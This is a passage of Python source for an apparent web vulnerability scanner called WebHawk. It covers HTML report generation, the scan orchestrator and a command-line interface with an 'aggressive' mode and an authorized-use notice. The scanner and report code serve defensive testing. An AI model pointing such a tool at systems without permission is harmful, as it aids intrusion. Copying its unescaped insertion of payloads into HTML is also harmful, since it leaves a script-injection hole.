                background: white; 
                padding: 0;
            }}
            .container {{ 
                box-shadow: none; 
                max-width: 100%;
                border-radius: 0;
            }}
            .vuln-card {{
                page-break-inside: avoid;
            }}
            .metric:hover {{
                transform: none;
                box-shadow: none;
            }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <!-- Header -->
        <div class="header">
            <div class="header-content">
                <div class="header-top">
                    <div class="logo">🦅 WEBHAWK v2.0</div>
                    <div class="scan-id">SCAN-{hashlib.md5(f'{self.domain}{datetime.now()}'.encode()).hexdigest()[:8].upper()}</div>
                </div>
                <h1>Security Assessment Report</h1>
                <div class="target-info">{self.domain}</div>
                <div class="meta-info">
                    {datetime.now().strftime('%Y-%m-%d %H:%M:%S UTC')} · 
                    Mode: {'AGGRESSIVE' if self.aggressive else 'STANDARD'}
                </div>
            </div>
        </div>
        
        <!-- Executive Summary -->
        <div class="executive-summary">
            <div class="summary-title">Executive Summary</div>
            <div class="metrics-grid">
                <div class="metric info">
                    <div class="metric-value">{len(self.discovered_endpoints)}</div>
                    <div class="metric-label">Endpoints</div>
                </div>
                <div class="metric {'critical' if len(self.vulnerabilities) > 0 else 'success'}">
                    <div class="metric-value">{len(self.vulnerabilities)}</div>
                    <div class="metric-label">Vulnerabilities</div>
                </div>
                <div class="metric critical">
                    <div class="metric-value">{len([v for v in self.vulnerabilities if v['severity'] == 'CRITICAL'])}</div>
                    <div class="metric-label">Critical</div>
                </div>
                <div class="metric high">
                    <div class="metric-value">{len([v for v in self.vulnerabilities if v['severity'] == 'HIGH'])}</div>
                    <div class="metric-label">High</div>
                </div>
                <div class="metric medium">
                    <div class="metric-value">{len([v for v in self.vulnerabilities if v['severity'] == 'MEDIUM'])}</div>
                    <div class="metric-label">Medium</div>
                </div>
                <div class="metric info">
                    <div class="metric-value">{len(self.headers_issues)}</div>
                    <div class="metric-label">Header Issues</div>
                </div>
            </div>
        </div>
        
        <!-- Endpoints Section -->
        <div class="section">
            <div class="section-header">
                <div class="section-title">📍 Discovered Endpoints</div>
                <div class="section-subtitle">All accessible endpoints found during reconnaissance</div>
            </div>
            <table>
                <thead>
                    <tr>
                        <th>URL</th>
                        <th>Status</th>
                        <th>Size</th>
                        <th>Server</th>
                    </tr>
                </thead>
                <tbody>
"""
        
        for ep in self.discovered_endpoints:
            html += f"""
                    <tr>
                        <td><code>{ep['url']}</code></td>
                        <td>{ep['status']}</td>
                        <td>{ep.get('length', 'N/A')} bytes</td>
                        <td>{ep.get('server', 'Unknown')}</td>
                    </tr>
"""
        
        html += """
                </tbody>
            </table>
        </div>
        
        <!-- Vulnerabilities Section -->
        <div class="section">
            <div class="section-header">
                <div class="section-title">🚨 Vulnerabilities Found</div>
                <div class="section-subtitle">Security issues discovered during testing</div>
            </div>
"""
        
        if self.vulnerabilities:
            # Group by severity
            for severity in ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW']:
                vulns = [v for v in self.vulnerabilities if v['severity'] == severity]
                if vulns:
                    html += f"""
            <div class="severity-group">
                <div class="severity-header" style="--severity-color: var(--{severity.lower()});">
                    <div class="severity-indicator"></div>
                    <div class="severity-title">{severity} Severity</div>
                    <div class="severity-count">{len(vulns)} issue{'s' if len(vulns) > 1 else ''}</div>
                </div>
"""
                    for vuln in vulns:
                        html += f"""
                <div class="vuln-card {vuln['severity']}">
                    <div class="vuln-header">
                        <div class="vuln-type">{vuln['type']}</div>
                        <span class="severity-badge">{vuln['severity']}</span>
                    </div>
                    <div class="vuln-body">
                        <div class="vuln-detail">
                            <div class="detail-label">URL</div>
                            <div class="detail-content"><code>{vuln['url']}</code></div>
                        </div>
                        <div class="vuln-detail">
                            <div class="detail-label">Parameter</div>
                            <div class="detail-content"><code>{vuln['parameter']}</code></div>
                        </div>
                        <div class="vuln-detail">
                            <div class="detail-label">Payload</div>
                            <div class="detail-content"><code>{vuln['payload']}</code></div>
                        </div>
                        <div class="vuln-detail">
                            <div class="detail-label">Evidence</div>
                            <div class="detail-content">{vuln['evidence']}</div>
                        </div>
                    </div>
                </div>
"""
                    html += """
            </div>
"""
        else:
            html += """
            <div class="status-success">
                <h2>No vulnerabilities detected!</h2>
                <p style="margin-top: 12px;">The scanned endpoints appear to be secure against the tested attack vectors.</p>
            </div>
"""
        
        html += """
        </div>
"""
        
        # Security Headers Section
        if self.headers_issues:
            html += """
        <div class="section">
            <div class="section-header">
                <div class="section-title">🛡️ Missing Security Headers</div>
                <div class="section-subtitle">HTTP security headers that should be implemented</div>
            </div>
            <table>
                <thead>
                    <tr>
                        <th>Header</th>
                        <th>Impact</th>
                    </tr>
                </thead>
                <tbody>
"""
            for issue in self.headers_issues[:10]:  # Show first 10
                html += f"""
                    <tr>
                        <td><code>{issue['missing_header']}</code></td>
                        <td>{issue['impact']}</td>
                    </tr>
"""
            html += """
                </tbody>
            </table>
        </div>
"""
        
        html += f"""
        <!-- Footer -->
        <div class="footer">
            <div class="footer-content">
                <div class="footer-brand">🦅 WebHawk v2.0</div>
                <div class="footer-meta">Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S UTC')}</div>
            </div>
        </div>
    </div>
</body>
</html>
"""
        
        with open(output_file, 'w') as f:
            f.write(html)
        
        print(f"{Colors.GREEN}[✓] HTML report: {output_file}{Colors.END}")

    def scan(self, output_format: str = 'both', output_dir: str = '.'):
        """Main scanning orchestrator"""
        start_time = time.time()
        
        self.print_banner()
        
        # Phase 1: Discovery
        endpoints = self.discover_endpoints()
        print(f"\n{Colors.CYAN}{'═' * 50}")
        print(f"[*] Discovery complete: {len(endpoints)} endpoints found")
        print(f"{'═' * 50}{Colors.END}\n")
        
        if not endpoints:
            print(f"{Colors.YELLOW}[!] No endpoints discovered. Exiting.{Colors.END}")
            return
        
        # Phase 2: Vulnerability Testing
        self.run_security_tests(endpoints)
        
        # Calculate scan time
        scan_duration = time.time() - start_time
        
        # Final Summary
        print(f"\n{Colors.HEADER}{'═' * 60}{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}{'SCAN COMPLETE':^60}{Colors.END}")
        print(f"{Colors.HEADER}{'═' * 60}{Colors.END}")
        print(f"\n{Colors.BOLD}Summary:{Colors.END}")
        print(f"  ├─ Scan Duration: {scan_duration:.2f}s")
        print(f"  ├─ Endpoints: {len(self.discovered_endpoints)}")
        print(f"  ├─ Vulnerabilities: {len(self.vulnerabilities)}")
        
        if self.vulnerabilities:
            vuln_counts = {
                'CRITICAL': len([v for v in self.vulnerabilities if v['severity'] == 'CRITICAL']),
                'HIGH': len([v for v in self.vulnerabilities if v['severity'] == 'HIGH']),
                'MEDIUM': len([v for v in self.vulnerabilities if v['severity'] == 'MEDIUM']),
            }
            print(f"  │  ├─ {Colors.RED}Critical: {vuln_counts['CRITICAL']}{Colors.END}")
            print(f"  │  ├─ {Colors.YELLOW}High: {vuln_counts['HIGH']}{Colors.END}")
            print(f"  │  └─ {Colors.YELLOW}Medium: {vuln_counts['MEDIUM']}{Colors.END}")
        
        print(f"  └─ Missing Security Headers: {len(self.headers_issues)}")
        print(f"{Colors.HEADER}{'═' * 60}{Colors.END}\n")
        
        # Generate Reports with auto-incrementing index
        domain_name = urlparse(self.domain).netloc.replace(':', '_').replace('.', '_')
        
        if output_format in ['json', 'both']:
            json_file = self.get_unique_filename(output_dir, f"webhawk_report_{domain_name}", "json")
            self.generate_json_report(json_file)
        
        if output_format in ['html', 'both']:
            html_file = self.get_unique_filename(output_dir, f"webhawk_report_{domain_name}", "html")
            self.generate_html_report(html_file)
        
        print(f"\n{Colors.GREEN}{Colors.BOLD}[✓] Scan completed successfully!{Colors.END}\n")


def main():
    parser = argparse.ArgumentParser(
        description='WebHawk - Advanced Web Security Scanner',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""{Colors.CYAN}
Examples:
  %(prog)s -d example.com
  %(prog)s -d https://example.com -o json
  %(prog)s -d example.com -t 15 --threads 15 --aggressive
  %(prog)s -d example.com -o html --output-dir ./reports
  
Security Notice:
  This tool is for authorized security testing only.
  Unauthorized use may be illegal. Always get permission first.
{Colors.END}
        """
    )
    
    parser.add_argument('-d', '--domain', required=True, 
                       help='Target domain (e.g., example.com or https://example.com)')
    parser.add_argument('-o', '--output', choices=['json', 'html', 'both'], default='both',
                       help='Report format: json, html, or both (default: both)')
    parser.add_argument('-t', '--timeout', type=int, default=10,
                       help='Request timeout in seconds (default: 10)')
    parser.add_argument('--threads', type=int, default=10,
                       help='Number of concurrent threads (default: 10)')
    parser.add_argument('--aggressive', action='store_true',
                       help='Enable aggressive scanning mode (more tests, may trigger WAF)')
    parser.add_argument('--output-dir', default='.',
                       help='Output directory for reports (default: current directory)')
    
    args = parser.parse_args()
    
    # Banner
    print(f"{Colors.BOLD}{Colors.CYAN}")
    print("=" * 60)
    print(" " * 20 + "WebHawk v2.0")
    print(" " * 15 + "Advanced Security Scanner")
    print("=" * 60)
    print(f"{Colors.END}")
    
    # Create output directory
    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    
    # Run scanner
    try:
        scanner = WebHawk(
            args.domain, 
            timeout=args.timeout, 
            threads=args.threads,
            aggressive=args.aggressive
        )
        scanner.scan(output_format=args.output, output_dir=args.output_dir)
    except KeyboardInterrupt:
        print(f"\n\n{Colors.RED}[!] Scan interrupted by user{Colors.END}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Colors.RED}[!] Fatal error: {str(e)}{Colors.END}")
        sys.exit(1)


if __name__ == '__main__':
    main()
